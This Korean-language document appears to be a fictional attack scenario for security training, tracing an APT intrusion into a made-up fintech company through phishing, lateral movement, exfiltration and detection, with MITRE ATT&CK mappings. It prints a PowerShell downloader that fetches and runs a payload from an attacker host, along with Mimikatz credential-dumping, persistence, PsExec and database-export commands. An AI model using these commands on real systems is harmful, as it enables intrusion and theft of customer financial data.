# Operation Dark Vine - 공격 시나리오 상세

## 1. 배경

### 대상 조직
- **회사명**: 한국디지털금융 주식회사 (KDF)
- **업종**: 금융 서비스 (온라인 결제, 자산관리)
- **규모**: 직원 500명, 고객 200만명
- **인프라**: On-premise + AWS 하이브리드 환경

### 네트워크 구성

```
[인터넷]
    │
[방화벽/IDS] ── 10.10.0.0/16
    │
    ├── DMZ (10.10.1.0/24)
    │   ├── 웹서버 (10.10.1.10)
    │   ├── 메일서버 (10.10.1.20)
    │   └── DNS서버 (10.10.1.30)
    │
    ├── 업무망 (10.10.10.0/24)
    │   ├── 사용자 PC (10.10.10.50~200)
    │   ├── 프린터 (10.10.10.240~250)
    │   └── 파일서버 (10.10.10.5)
    │
    ├── 서버망 (10.10.20.0/24)
    │   ├── AD DC (10.10.20.10)
    │   ├── DB서버 (10.10.20.50)
    │   ├── 애플리케이션서버 (10.10.20.60)
    │   └── 백업서버 (10.10.20.70)
    │
    └── 보안관제 (10.10.30.0/24)
        ├── SIEM (10.10.30.10)
        ├── EDR관리서버 (10.10.30.20)
        └── SOC워크스테이션 (10.10.30.50~55)
```

---

## 2. 공격 그룹 프로필

| 항목 | 내용 |
|------|------|
| **그룹명** | DarkVine |
| **추정 국적** | 불명 (동북아 지역 추정) |
| **활동 기간** | 2022년~ |
| **주요 타겟** | 금융, 핀테크, 가상자산 거래소 |
| **특징** | 한글 문서(HWP) 활용, 장기 잠복, 저속 유출 |
| **TTP** | 스피어피싱 → Living-off-the-Land → 커스텀 RAT |

---

## 3. 공격 시나리오 (단계별)

### Phase 1: 정찰 (Reconnaissance) - 11월 1일~17일

공격자는 LinkedIn, 회사 홈페이지, 채용공고를 통해 타겟 조직 정보를 수집했다.

**수집 정보:**
- 인사팀 담당자: 박지연 과장 (park.jy@kdf.co.kr)
- IT인프라팀 담당자: 이승호 대리 (lee.sh@kdf.co.kr)
- 사내 메일 시스템: Microsoft Exchange
- VPN: Cisco AnyConnect
- EDR: CrowdStrike Falcon (채용공고에서 확인)

**MITRE ATT&CK:**
- T1593 - Search Open Websites/Domains
- T1589 - Gather Victim Identity Information

---

### Phase 2: 무기화 & 전달 (Weaponization & Delivery) - 11월 18일

공격자는 "2024년 하반기 연봉협상 안내" 제목의 HWP 문서를 제작했다.

**악성 문서 특성:**
- 파일명: `2024_하반기_연봉협상_안내문.hwp`
- 크기: 487 KB
- MD5: `a3f5b8c2d1e4f6a7b8c9d0e1f2a3b4c5`
- SHA256: `e7d3f1a2b4c6d8e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4`
- 내부 OLE 오브젝트에 악성 PostScript 코드 포함
- PostScript → PowerShell 실행 체인

**피싱 메일:**
```
From: hr-notice@kdf-benefits.com (도메인 유사 사칭)
To: park.jy@kdf.co.kr
Subject: [긴급] 2024년 하반기 연봉협상 안내 - 11/20까지 확인 요청
Date: Mon, 18 Nov 2024 08:32:15 +0900

박지연 과장님,

안녕하세요. 인사관리팀입니다.
2024년 하반기 연봉협상 관련 안내문을 첨부드립니다.

첨부된 문서를 확인하시고 11월 20일(수)까지
의견 회신 부탁드립니다.

감사합니다.

[첨부] 2024_하반기_연봉협상_안내문.hwp
```

**MITRE ATT&CK:**
- T1566.001 - Phishing: Spearphishing Attachment
- T1204.002 - User Execution: Malicious File

---

### Phase 3: 악용 & 설치 (Exploitation & Installation) - 11월 18일 09:47 KST

박지연 과장이 HWP 문서를 열자, 내장된 PostScript가 실행되어 PowerShell이 동작했다.

**실행 체인:**
```
hwp.exe
 └── gbb.exe (한글 PostScript 엔진)
      └── cmd.exe /c powershell.exe -nop -w hidden -enc [Base64]
           └── PowerShell: IEX(New-Object Net.WebClient).DownloadString(...)
                └── update.exe (C:\Users\parkjy\AppData\Local\Temp\)
                     └── svchost_helper.exe (지속성 확보용)
```

**Base64 디코딩 결과 (PowerShell 1단계):**
```powershell
$wc = New-Object System.Net.WebClient;
$wc.Headers.Add("User-Agent","Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
$payload = $wc.DownloadString("https://cdn-storage.darkcloud[.]live/assets/update.dat");
$bytes = [Convert]::FromBase64String($payload);
$path = "$env:LOCALAPPDATA\Temp\update.exe";
[IO.File]::WriteAllBytes($path, $bytes);
Start-Process $path -WindowStyle Hidden;
```

**다운로드된 RAT (update.exe):**
- 종류: 커스텀 RAT ("VineRAT"으로 명명)
- 기능: 명령 실행, 파일 업/다운로드, 스크린샷, 키로깅, 프로세스 인젝션
- C2 프로토콜: HTTPS (443/tcp), 도메인 프론팅 사용
- 지속성: 레지스트리 Run 키 + 작업 스케줄러

**지속성 메커니즘:**
```
레지스트리: HKCU\Software\Microsoft\Windows\CurrentVersion\Run
  "WindowsUpdateHelper" = "C:\Users\parkjy\AppData\Roaming\Microsoft\svchost_helper.exe"

작업 스케줄러: "Microsoft\Windows\UpdateService\UpdateCheck"
  실행주기: 매 4시간
  실행파일: C:\Users\parkjy\AppData\Roaming\Microsoft\svchost_helper.exe
```

**MITRE ATT&CK:**
- T1059.001 - Command and Scripting Interpreter: PowerShell
- T1055.012 - Process Injection: Process Hollowing
- T1547.001 - Boot or Logon Autostart Execution: Registry Run Keys
- T1053.005 - Scheduled Task

---

### Phase 4: C2 통신 (Command and Control) - 11월 18일~25일

**C2 인프라:**
| 구분 | 값 |
|------|-----|
| Primary C2 | api-service.darkcloud[.]live (45.77.128[.]93) |
| Fallback C2 | cdn-assets.cloudfront-cdn[.]xyz (103.45.67[.]221) |
| 통신 방식 | HTTPS (TLS 1.2), 20~40분 간격 비콘 |
| 도메인 프론팅 | 합법적 CDN 도메인을 SNI로 사용 |
| 데이터 인코딩 | XOR + Base64, 커스텀 프로토콜 |

**비콘 패턴:**
- 최초 접속: 즉시 시스템 정보 전송
- 이후: 20~40분 랜덤 간격으로 체크인
- 업무시간(09:00~18:00) 외에는 비콘 간격 2시간으로 증가
- 주말에는 비콘 중단 (탐지 회피)

---

### Phase 5: 내부 이동 (Lateral Movement) - 11월 20일~23일

**자격증명 수집 (11월 20일):**
```
명령: C:\Windows\Temp\m.exe sekurlsa::logonpasswords
도구: Mimikatz (파일명 변경, m.exe)
결과:
  - parkjy / P@ssw0rd2024!  (인사팀)
  - lee.sh / Kdf@2024#      (IT인프라팀) ← 도메인 관리자 그룹
```

**내부 이동 경로:**
```
[박지연 PC]          [이승호 PC]           [AD DC]              [DB서버]
10.10.10.112    →    10.10.10.87     →    10.10.20.10    →    10.10.20.50
 (parkjy)       RDP   (lee.sh)       PsExec (Domain Admin)     (sa 계정)
 11/18 감염            11/20 감염            11/21 접근           11/23 접근
```

**사용 도구 & 기법:**
- `net user /domain` - 도메인 사용자 열거
- `nltest /dclist:kdf.local` - 도메인 컨트롤러 확인
- `net group "Domain Admins" /domain` - 관리자 그룹 확인
- RDP (3389/tcp) - 10.10.10.112 → 10.10.10.87
- PsExec - 10.10.10.87 → 10.10.20.10

**MITRE ATT&CK:**
- T1003.001 - OS Credential Dumping: LSASS Memory
- T1021.001 - Remote Services: Remote Desktop Protocol
- T1021.002 - Remote Services: SMB/Windows Admin Shares
- T1087.002 - Account Discovery: Domain Account

---

### Phase 6: 목적 달성 (Data Exfiltration) - 11월 23일~25일

**타겟 데이터:**
- DB서버 (10.10.20.50)의 고객 금융거래 데이터
- `KDF_PROD` 데이터베이스 → `dbo.Transactions` 테이블
- 약 85만 건의 거래 내역 (카드번호, 거래금액, 가맹점 정보)

**유출 과정:**
```
1. DB 쿼리 실행 (11/23 23:14)
   sqlcmd -S 10.10.20.50 -U sa -P [password] -Q "SELECT * FROM KDF_PROD.dbo.Transactions WHERE TransDate > '2024-01-01'" -o C:\Temp\export.csv

2. 데이터 압축 & 분할 (11/24 01:30)
   7za.exe a -p"DV2024!" -v50m C:\Temp\data.7z C:\Temp\export.csv
   → data.7z.001 (50MB), data.7z.002 (50MB), data.7z.003 (32MB)

3. HTTPS를 통한 유출 (11/24 02:00~04:30)
   VineRAT의 파일 업로드 기능 사용
   → api-service.darkcloud[.]live/upload 엔드포인트로 전송
   → 약 2시간 30분에 걸쳐 50MB씩 저속 전송
```

**MITRE ATT&CK:**
- T1005 - Data from Local System
- T1560.001 - Archive Collected Data: Archive via Utility
- T1041 - Exfiltration Over C2 Channel
- T1048 - Exfiltration Over Alternative Protocol

---

### Phase 7: 탐지 (Detection) - 11월 25일 09:15 KST

**탐지 경위:**
SOC 분석관이 월요일 아침 SIEM 대시보드 점검 중, 주말 동안 DB서버(10.10.20.50)에서
외부(45.77.128.93)로의 비정상적인 대량 아웃바운드 HTTPS 트래픽을 발견했다.

**탐지 근거:**
1. DB서버에서 외부 직접 통신은 정책상 차단 대상 (프록시 미경유)
2. 주말 새벽 시간대에 132MB의 아웃바운드 트래픽 발생
3. 목적지 IP(45.77.128.93)가 위협 인텔리전스 피드에 미등록
4. IDS에서 "ET TROJAN Possible APT C2 Communication" 알림 다수 발생

---

## 4. MITRE ATT&CK 매핑 요약

| Tactic | Technique | ID |
|--------|-----------|-----|
| Initial Access | Spearphishing Attachment | T1566.001 |
| Execution | PowerShell | T1059.001 |
| Execution | User Execution: Malicious File | T1204.002 |
| Persistence | Registry Run Keys | T1547.001 |
| Persistence | Scheduled Task | T1053.005 |
| Defense Evasion | Process Injection | T1055.012 |
| Credential Access | LSASS Memory | T1003.001 |
| Discovery | Domain Account Discovery | T1087.002 |
| Lateral Movement | Remote Desktop Protocol | T1021.001 |
| Lateral Movement | SMB/Windows Admin Shares | T1021.002 |
| Collection | Data from Local System | T1005 |
| Exfiltration | Exfiltration Over C2 Channel | T1041 |
| Command and Control | Encrypted Channel: HTTPS | T1071.001 |
